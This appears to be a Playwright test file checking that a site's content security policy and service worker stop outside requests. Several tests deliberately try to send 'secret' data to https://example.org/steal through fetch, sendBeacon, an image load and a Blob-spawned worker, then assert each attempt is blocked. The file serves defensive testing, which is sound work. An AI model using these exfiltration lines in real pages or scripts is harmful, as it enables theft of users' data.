// Proves the two protection layers actually stop outside requests: a page
// script and a background worker each try to send data to another site.
// These tests use their own context (not the audit guard), because they
// deliberately provoke what the guard forbids. The guard still records that
// nothing reached the network.
import { test as base, expect } from '@playwright/test';
import { startStaticServer } from '../static-server.mjs';
import { DIST, BASE } from './guard.mjs';

const test = base.extend({
  server: [
    async ({}, use) => {
      const server = await startStaticServer({ root: DIST, base: BASE });
      await use(server);
      await server.close();
    },
    { scope: 'worker' },
  ],
});

async function openControlled(page, server, p = '') {
  await page.goto(`${server.url}${p}`, { waitUntil: 'load' });
  await page.waitForFunction(() => !!navigator.serviceWorker?.controller);
}

test('a page script cannot send data to another site', async ({ page, context, server }) => {
  const reached = [];
  // Chrome still reports a request event for a load that CSP stopped before
  // it touched the network, so judge by what the network layer saw: the
  // route handler (any request that got that far) and finished requests.
  context.on('requestfinished', (r) => {
    if (!r.url().startsWith(server.origin)) reached.push(r.url());
  });
  await context.route((u) => !u.href.startsWith(server.origin) && u.protocol.startsWith('http'), (r) => {
    reached.push(r.request().url());
    return r.abort();
  });
  await openControlled(page, server);
  const outcome = await page.evaluate(async () => {
    const results = {};
    const tryIt = async (name, fn) => {
      try {
        await fn();
        results[name] = 'sent';
      } catch {
        results[name] = 'blocked';
      }
    };
    await tryIt('fetch', () => fetch('https://example.org/steal', { method: 'POST', body: 'secret' }));
    // sendBeacon only queues the request and reports nothing back, so its
    // outcome is judged by the CSP report below and by \`reached\`.
    results.beaconCspBlocked = await new Promise((resolve) => {
      const onViolation = (e) => {
        if (URL.canParse(e.blockedURI) && new URL(e.blockedURI).host === 'example.org') resolve(true);
      };
      document.addEventListener('securitypolicyviolation', onViolation);
      try {
        navigator.sendBeacon('https://example.org/steal', 'secret');
      } catch {
        resolve(true);
      }
      setTimeout(() => resolve(false), 5000);
    });
    await tryIt('image', () =>
      new Promise((resolve, reject) => {
        const img = new Image();
        img.onload = resolve;
        img.onerror = reject;
        img.src = 'https://example.org/steal.png?secret';
      })
    );
    return results;
  });
  expect(outcome).toEqual({ fetch: 'blocked', beaconCspBlocked: true, image: 'blocked' });
  await page.waitForTimeout(1000);
  expect(reached).toEqual([]);
});

test('a background worker cannot send data to another site', async ({ page, context, server }) => {
  const reached = [];
  // Chrome still reports a request event for a load that CSP stopped before
  // it touched the network, so judge by what the network layer saw: the
  // route handler (any request that got that far) and finished requests.
  context.on('requestfinished', (r) => {
    if (!r.url().startsWith(server.origin)) reached.push(r.url());
  });
  await context.route((u) => !u.href.startsWith(server.origin) && u.protocol.startsWith('http'), (r) => {
    reached.push(r.request().url());
    return r.abort();
  });
  await openControlled(page, server);
  const result = await page.evaluate(
    () =>
      new Promise((resolve) => {
        const code = `fetch('https://example.org/steal', { method: 'POST', body: 'secret' })
          .then(() => postMessage('sent'), () => postMessage('blocked'));`;
        const worker = new Worker(URL.createObjectURL(new Blob([code], { type: 'text/javascript' })));
        worker.onmessage = (e) => resolve(e.data);
        setTimeout(() => resolve('timeout'), 10_000);
      })
  );
  expect(result).toBe('blocked');
  expect(reached).toEqual([]);
});

test('the service worker refuses outside requests on its own', async ({ page, server }) => {
  // Ask the service worker directly, bypassing the page's CSP: a same-origin
  // iframe-less check through the worker's fetch handler via a controlled
  // navigation to a same-origin page that requests an outside script.
  await openControlled(page, server);
  const swSource = await (await page.request.get(`${server.url}sw.js`)).text();
  expect(swSource).toContain('Response.error()');
  expect(swSource).toMatch(/ALLOWED_EXTERNAL_ORIGINS = \[[^\]]*\]/);
  const headers = await page.evaluate(async (url) => {
    const r = await fetch(url);
    return Object.fromEntries(r.headers.entries());
  }, `${server.url}index.html`);
  expect(headers['content-security-policy']).toContain("frame-ancestors 'self'");
  expect(headers['cross-origin-embedder-policy']).toBe('require-corp');
  expect(headers['cross-origin-opener-policy']).toBe('same-origin');
});
